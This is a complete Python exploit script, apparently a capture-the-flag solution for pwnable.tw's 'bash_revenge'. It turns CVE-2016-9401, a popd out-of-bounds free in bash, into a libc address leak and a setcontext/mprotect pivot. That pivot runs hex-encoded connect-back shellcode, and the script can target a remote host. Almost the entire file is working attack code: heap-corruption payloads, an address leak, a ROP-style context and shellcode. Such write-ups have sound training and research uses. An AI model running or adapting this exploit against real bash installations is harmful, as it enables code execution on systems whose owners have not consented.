#!/usr/bin/env python3
# pwnable.tw bash_revenge exploit
#
# CVE-2016-9401 (popd +-N OOB free) frees a fake bash-malloc chunk planted in
# the 128-byte input buffer (localbuf, 0x6b7c40).  The PIPESTATUS SHELL_VAR
# reclaims that chunk, and the next input line overwrites its fields.  That
# gives an arbitrary read through `value` and a call primitive through
# `dynamic_value` (find_variable calls it on every lookup).
#   stage 1: leak read@got -> libc base
#   stage 2: dynamic_value = gets; the line gets reads rewrites the struct
#            with dynamic_value = setcontext+0x35 and a full ucontext, so the
#            PIPESTATUS update right after the command pivots into
#            mprotect(.bss, RWX) and the connect-back shellcode.
import argparse, os, select, socket, struct, subprocess, sys, threading, time

HERE = os.path.dirname(os.path.abspath(__file__))
CHROOT = os.path.join(HERE, 'public', 'chroot')

LOCALBUF = 0x6b7c40
H_OFF = 0x40
B = LOCALBUF + H_OFF + 8      # fake chunk body / SHELL_VAR address
P_OFF = 0x38                 # slot holding the pointer popd frees
M = (LOCALBUF + P_OFF)//8     # popd +-M
NAME_OFF = 0x20
NAME_ADDR = LOCALBUF + NAME_OFF

READ_OFF   = 0xf7250
GETS_OFF   = 0x6ed80
SETCTX_OFF = 0x47b75
MPROT_OFF  = 0x101770

PROMPT = b'bash-4.3$ '

# socket(2,1,0); connect(fd,{127.0.0.1:1337}); read(fd); write(1)
SHELLCODE = bytes.fromhex(
    '31d2'                # xor edx,edx
    'b829000000'          # mov eax,41
    'bf02000000'          # mov edi,2
    'be01000000'          # mov esi,1
    '0f05'                # syscall
    '89c7'                # mov edi,eax
    '4883ec20'            # sub rsp,0x20
    'c7042402000539'      # mov dword [rsp],0x39050002
    'c74424047f000001'    # mov dword [rsp+4],0x0100007f
    'b82a000000'          # mov eax,42
    '4889e6'              # mov rsi,rsp
    'ba10000000'          # mov edx,16
    '0f05'                # syscall
    '31c0'                # xor eax,eax
    '4889e6'              # mov rsi,rsp
    'ba00010000'          # mov edx,0x100
    '0f05'                # syscall  read(fd,rsp,0x100)
    '89c2'                # mov edx,eax
    'b801000000'          # mov eax,1
    'bf01000000'          # mov edi,1
    '0f05'                # syscall  write(1,rsp,n)
    'b83c000000'          # mov eax,60
    '31ff'                # xor edi,edi
    '0f05'                # syscall
)
assert b'\n' not in SHELLCODE


class Conn:
    def __init__(self, sock=None, proc=None):
        self.sock, self.proc, self.buf = sock, proc, b''

    def send(self, data):
        if self.sock:
            self.sock.sendall(data)
        else:
            self.proc.stdin.write(data); self.proc.stdin.flush()

    def read_some(self, timeout):
        if self.sock:
            r, _, _ = select.select([self.sock], [], [], timeout)
            if r:
                d = self.sock.recv(65536)
                if d:
                    self.buf += d
        else:
            fds = [self.proc.stdout, self.proc.stderr]
            r, _, _ = select.select(fds, [], [], timeout)
            for f in r:
                d = os.read(f.fileno(), 65536)
                if d:
                    self.buf += d

    def until(self, marker, timeout=3.0):
        end = time.time() + timeout
        while marker not in self.buf and time.time() < end:
            self.read_some(0.05)
        i = self.buf.find(marker)
        if i < 0:
            return None
        out, self.buf = self.buf[:i+len(marker)], self.buf[i+len(marker):]
        return out

    def close(self):
        if self.sock:
            self.sock.close()
        else:
            self.proc.kill()


def blk1():
    b = bytearray(b' ' * 128)
    s = ('popd +-%d;A=1;echo M1 >&2 #' % M).encode()
    b[0:len(s)] = s
    b[P_OFF:P_OFF+8] = struct.pack('<Q', B)
    b[H_OFF:H_OFF+8] = struct.pack('<Q', 0x30555503f7)
    b[0x78:0x7c] = struct.pack('<I', 0x30)
    b[0x7f] = 0x0a
    return bytes(b)


def blk2(dyn, val=0):
    b = bytearray(b' ' * 128)
    ct = b'echo "$PIPESTATUS" >&2 #'
    b[0:len(ct)] = ct
    b[NAME_OFF:NAME_OFF+11] = b'PIPESTATUS\x00'
    b[0x48:0x50] = struct.pack('<Q', NAME_ADDR)
    b[0x50:0x58] = struct.pack('<Q', val)
    b[0x60:0x68] = struct.pack('<Q', dyn)
    b[0x70:0x74] = struct.pack('<I', 0)
    b[0x7f] = 0x0a
    return bytes(b)


def start_flag_server(port=1337):
    srv = socket.socket()
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(('127.0.0.1', port))
    srv.listen(1)
    def run():
        try:
            c, _ = srv.accept()
            c.sendall(b'FLAG{local_test_flag}\n')
            c.close()
        except Exception:
            pass
    threading.Thread(target=run, daemon=True).start()
    return srv


def connect_local():
    cmd = [CHROOT+'/lib64/ld-linux-x86-64.so.2', '--library-path', CHROOT+'/lib/x86_64-linux-gnu',
           CHROOT+'/bin/bash', '--noprofile', '--norc', '-i']
    p = subprocess.Popen(cmd, stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                         stderr=subprocess.PIPE, cwd='/')
    return Conn(proc=p)


def connect_remote(host, port):
    return Conn(sock=socket.create_connection((host, port), timeout=10))


def sync(conn, timeout=3.0):
    """Wait for the prompt if it is shown; otherwise give bash time to read."""
    if conn.until(PROMPT, timeout) is None:
        time.sleep(0.3)


def exploit_once(conn):
    sync(conn)
    conn.send(blk1())
    sync(conn)
    conn.send(blk2(0, 0x6b2288))          # leak read@got through value
    seg = conn.until(PROMPT) or conn.buf
    conn.buf = b''
    line = seg.split(b'\n')[0]
    if not (1 <= len(line) <= 6):
        return None
    read_addr = int.from_bytes(line + b'\x00'*(8-len(line)), 'little')
    base = read_addr - READ_OFF
    if base & 0xfff or base < 0x700000000000:
        return None
    gets, setctx, mprot = base+GETS_OFF, base+SETCTX_OFF, base+MPROT_OFF
    for v in (gets, setctx, mprot):
        if b'\n' in struct.pack('<Q', v):
            return None                  # would terminate the gets line early
    line_buf = bytearray(b'\x00' * (0x140 + len(SHELLCODE)))
    def put(o, v):
        line_buf[o:o+8] = struct.pack('<Q', v)
    put(0x00, NAME_ADDR)     # keep the hash-lookup name valid
    put(0x18, setctx)        # dynamic_value for the next find_variable
    put(0x68, 0x6b7000)      # setcontext: rdi = page to mprotect
    put(0x70, 0x2000)        # rsi = length
    put(0x88, 7)            # rdx = PROT_RWX
    put(0xa0, B + 0x100)     # rsp
    put(0xa8, mprot)         # rip = mprotect
    put(0x100, B + 0x140)    # mprotect return address -> shellcode
    line_buf[0x140:0x140+len(SHELLCODE)] = SHELLCODE
    if b'\n' in bytes(line_buf):
        return None
    conn.send(blk2(gets))
    time.sleep(0.2)
    conn.send(bytes(line_buf) + b'\n')
    end = time.time() + 4
    while time.time() < end:
        conn.read_some(0.1)
        if b'FLAG{' in conn.buf:
            i = conn.buf.find(b'FLAG{')
            j = conn.buf.find(b'}', i)
            return conn.buf[i:j+1]
    return None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--local', action='store_true', help='run the chroot bash locally')
    ap.add_argument('--host', default='chall.pwnable.tw')
    ap.add_argument('--port', type=int, default=10407)
    ap.add_argument('--tries', type=int, default=12)
    args = ap.parse_args()

    if args.local:
        start_flag_server()

    for i in range(args.tries):
        print('[attempt %d]' % i, file=sys.stderr)
        try:
            conn = connect_local() if args.local else connect_remote(args.host, args.port)
        except OSError as e:
            print('connect failed:', e, file=sys.stderr)
            time.sleep(0.5)
            continue
        try:
            flag = exploit_once(conn)
        except Exception as e:
            print('attempt error:', e, file=sys.stderr)
            flag = None
        if flag:
            print(flag.decode(errors='replace'))
            conn.close()
            return 0
        conn.close()
        time.sleep(0.2)
    print('failed', file=sys.stderr)
    return 1


if __name__ == '__main__':
    sys.exit(main())
